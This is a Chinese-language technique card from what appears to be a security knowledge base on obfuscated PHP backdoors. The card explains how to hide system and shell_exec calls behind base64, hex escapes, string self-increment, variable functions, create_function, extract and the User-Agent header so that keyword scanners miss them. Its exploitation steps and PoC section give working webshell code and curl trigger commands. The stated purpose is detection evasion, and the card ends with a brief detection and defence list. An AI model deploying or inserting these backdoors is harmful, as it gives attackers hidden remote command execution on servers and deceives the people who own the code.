---
id: web-php-rce-obfuscated-backdoor-variable-function-tricks
title: PHP 混淆后门常见写法：base64/十六进制/自增造串 + 变量函数 + create_function/extract/$_SERVER 通道 隐藏 system 调用
type: scenario
domain: web
path: web/php/rce
technique: php-obfuscated-backdoor-variable-function-tricks
tags:
- php
- backdoor
- webshell
- obfuscation
- variable-function
- base64
- create-function
- extract
- server-superglobal
- self-increment
- rce
- detection-evasion
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1359
  verified_at: '2026-12-17T12:21:10+08:00'
  notes: 已对照原文全文核对（文章无图片）：10 个后门示例所用函数与入口（base64/十六进制/str_replace/自增造串与变量函数、create_function、extract+get_defined_vars、$_SERVER HTTP_USER_AGENT、$_POST shellrox）与原文一致，base64 串解码逐条核对无误（c3lzdGVt=system、dW5hbWUgLWE7bHM7=uname -a;ls;、ZWNobyhzaGVsbF9leGVjKCRfKSk7=echo(shell_exec($_));、SFRUUF9VU0VSX0FHRU5U=HTTP_USER_AGENT）；原文机器翻译导致多处括号/引号错位，卡内 PoC 已注明为按语义整理的等价写法且未复跑；去重核对与既有单样式后门卡机制/写法集合不同。
url: /docs/web/php/rce/web-php-rce-obfuscated-backdoor-variable-function-tricks/
draft: false
kb_aliases:
- 有趣的 PHP 后门
- PHP 后门混淆写法
- PHP 隐蔽后门
- 变量函数后门
- create_function 后门
- extract 后门
- HTTP_USER_AGENT 后门
- 自增构造后门
---

## 一句话结论

一组 PHP 后门的"有趣"写法：核心都是把 `system`/`shell_exec` 等危险函数名和命令参数藏进 base64、十六进制转义、`str_replace`、字符串自增等间接层，再用变量函数 `$f($arg)` 调用，参数入口则换成 `$_REQUEST`/`$_GET` 数组位、`extract`+`get_defined_vars`、`$_SERVER`（HTTP_USER_AGENT）等，使源码里不出现明文的危险函数名和参数名，绕开简单的 `grep -E` 关键字查杀。

## 原理

- **变量函数**：PHP 中 `$f = 'system'; $f('id');` 等价于 `system('id')`。把函数名用 `base64_decode("c3lzdGVt")`、十六进制转义 `"\x73\x79\x73\x74\x65\x6d"` 或字符串自增拼出来再调用，源码中就没有 `system` 字面。
- **命令/参数藏进常量与编码**：`define("_", "dW5hbWUgLWE7bHM7")`（base64 = `uname -a;ls;`）后再 `base64_decode(_)` 取命令；或直接 `$_(base64_decode("aWQ="))` 执行 `id`。
- **create_function**：`create_function('$_', base64_decode("ZWNobyhzaGVsbF9leGVjKCRfKSk7"))` 把 base64 的函数体 `echo(shell_exec($_));` 编译成匿名函数后调用（PHP 7.2 弃用、8.0 移除），后门主体里看不到 `shell_exec`。
- **请求参数当函数名**：`$_ = $_GET[1]; $_($_GET[2]);`——`?1=system&2=id;uname` 直接指定函数名与命令。
- **extract + get_defined_vars**：`extract($_REQUEST, EXTR_PREFIX_ALL)` 后 `$_ = @get_defined_vars()['_REQUEST']` 取回请求数组，`define('_', $_[2]); ($_[1])(_);` 用 `$_REQUEST[1]` 当函数名、`$_REQUEST[2]` 当命令。
- **$_SERVER 超全局通道**：`$_SERVER[base64_decode('SFRUUF9VU0VSX0FHRU5U')]` 即 `HTTP_USER_AGENT`；`explode(',', ...)` 后 `$_[0]("{$_[1]}")`，请求头 `User-Agent: system,id` 即函数名+命令。
- **十六进制转义拼函数名**：把 `"\x73"`、`"\x79"` 等放进数组，经 `get_defined_vars()`/变量变量取回并拼成 `system`，命令来自 `$_GET["\x30"]` 或 `$_POST['shellrox']`（同样由 `"\x73\x68\x65\x6c"."\x6c\x72\x6f\x78"` 拼出参数名）。
- **str_replace 去噪声**：把带占位符/噪声的字符串用 `str_replace` 还原成 `system($_REQUEST[0])` 一类代码再执行。
- **非字母数字自增**：`$_` 用 `++` 自增逐字母生成 E/M/S/T/Y 存进数组，按 `[2][4][2][3][0][1]` 拼出 `SYSTEM` 再调用；整段代码可不用字母数字。
- **为什么能藏**：这些写法都仍然走 PHP 内置函数执行命令（不是 eval），但只要不在源码里写 `system`/`shell_exec`/`$_GET['cmd']` 这类明文，普通 `grep -E` 与简单关键字查杀就匹配不到；参数入口换成数组下标、请求头等不常见位置，扫描规则更难覆盖。

## 触发条件

- 后门 PHP 文件已落在 Web 可访问目录（或攻击者已有写文件能力），需要躲过静态关键字扫描与人工审计。
- 目标 PHP 版本支持所用特性：`create_function` 需 PHP ≤ 7.4（7.2 弃用）；字符串自增 `++` 在低版本 PHP 5/7 行为稳定，高版本需本地验证。
- 最终执行的函数（system/shell_exec 等）未被 `disable_functions` 禁用。

## 利用步骤

1. 按所选混淆写法生成 shell.php 并写入 Web 目录。
2. 按对应入口发送请求触发命令：
   - 示例01/02：`curl 'http://target/shell.php?0=id'`（函数名 base64、命令取 `$_REQUEST[0]`）；
   - 示例03：`curl 'http://target/shell.php?0=id'`（create_function 执行 base64 函数体 `echo(shell_exec($_));`）；
   - 示例04：`curl 'http://target/shell.php?1=system&2=id;uname'`（GET 直接传函数名+命令）；
   - 示例05：`$_REQUEST[1]` 为函数名、`$_REQUEST[2]` 为命令（`extract`+`get_defined_vars`）；
   - 示例06：`curl -A 'system,id' http://target/shell.php`（HTTP_USER_AGENT 通道）；
   - 示例07：`curl 'http://target/shell.php?0=id;uname%20-a'`（十六进制转义拼 system）；
   - 示例08：`curl 'http://target/shell.php?0=id'`（str_replace 还原调用）；
   - 示例09：`curl -d "shellrox=id;uname -a" -X POST 'http://target/shell.php'`（十六进制数组拼函数名与参数名）；
   - 示例10：`curl 'http://target/shell.php'`（非字母数字自增拼 SYSTEM，命令硬编码）。
3. 观察响应输出确认执行结果。

## PoC

原文示例代码经机器翻译后括号/引号多处错位，以下为按原文语义整理的等价最小写法（未在本机复跑）：

```php
<?php // 示例02：函数名 base64 解出 system，命令取 $_REQUEST[0]
error_reporting(0);
$_ = @base64_decode("c3lzdGVt");   // system
print($_($_REQUEST[0] ?? null));
exit;
// curl 'http://target/shell.php?0=id'
```

```php
<?php // 示例03：create_function 的 body 是 base64 的 echo(shell_exec($_));
error_reporting(0);
$_ = $_REQUEST[0];
$__ = @create_function('$_', base64_decode("ZWNobyhzaGVsbF9leGVjKCRfKSk7"));
$__($_);
exit;
```

```php
<?php // 示例04：GET 直接传函数名与命令
error_reporting(0);
$_ = $_GET[1];
$_($_GET[2]);
exit;
// curl 'http://target/shell.php?1=system&2=id;uname'
```

```php
<?php // 示例06：base64 的 HTTP_USER_AGENT 通道
error_reporting(0);
$_ = @explode(',', $_SERVER[base64_decode('SFRUUF9VU0VSX0FHRU5U')]);
$_[0]("{$_[1]}");
exit;
// curl -A 'system,id' http://target/shell.php
```

```php
<?php // 示例09：十六进制转义拼出 system 与 POST 参数名 shellrox
$_ = ["\x73\x79"."\x74\x65\x6d", "\x73\x68\x65\x6c", "\x6c\x72\x6f\x78"];
$_[0]($_POST[$_[1].$_[2]]);
// curl -d "shellrox=id;uname -a" -X POST 'http://target/shell.php'
```

说明：示例01（`base64_decode` 函数名 + `define` 常量藏 base64 命令）、示例05（`extract($_REQUEST, EXTR_PREFIX_ALL)` + `get_defined_vars()`）、示例07/08（十六进制/`str_replace` 拼装）、示例10（非字母数字自增造 `SYSTEM`）原文代码均有缺损，未逐一整理成可执行 PoC。

## 变体与关联

- 同类的"后门/WebShell 隐藏"卡：[[web-php-rce-header-gated-backdoor-call-user-func]]（请求头门控 + chr 拼 system + call_user_func）、[[web-php-rce-webshell-business-data-carrier-obfuscation]]（10 种业务数据载体隐写）、[[web-php-rce-eval-var-dump-superglobal-variable-function]]。
- 非字母数字自增构造的深入卡：[[web-php-rce-no-alnum-self-increment-variable-function]]、[[web-php-rce-no-alnum-array-string-boolean-index-self-increment]]、[[web-php-rce-no-alnum-variable-variable-xor-short-webshell]]。
- 后门分析视角：[[code-analysis-reverse-obfuscation-php-self-increment-variable-method-webshell-analysis]]、[[code-analysis-reverse-obfuscation-php-strreplace-padding-concat-create-function]]。
- 原文 TIPS 提示的延伸方向：在固定值里藏 shellcode、滥用数组、局部函数拼接与变量定义、base64_decode/bin2hex/error_reporting(0)、复用系统已有的 GET/POST 请求、处理 `$_SERVER` 全局值、研究 PHP 站点文件感染方法。
- 边界：这些只是混淆写法，最终仍调用 PHP 内置函数，`disable_functions`、`open_basedir`、现代 AV/主机扫描与 AI 检测仍能识别；PHP 8 移除 create_function、未定义常量处理收紧，部分示例需改写法。

## 检测与防御

- 检测：源码中 `base64_decode` 结果直接当函数调用（`$x(...)`）、`extract($_REQUEST`、`get_defined_vars`、`create_function`、`$_SERVER['HTTP_*']` 作为函数名/命令来源、成片 `"\x.."` 转义拼接、大量 `++` 自增循环、`str_replace` 还原调用等特征组合；Web 目录新增/篡改 php 文件（文件完整性监控）；请求头/参数出现函数名（system、shell_exec 等）与命令混杂。
- 防御：PHP 升级到 8.x（移除 create_function 等旧特性）、`disable_functions` 禁用执行函数、`open_basedir`、Web 目录只读与最小权限、文件完整性监控与定期 D 盾/webshell 扫描、WAF 拦截异常请求特征。
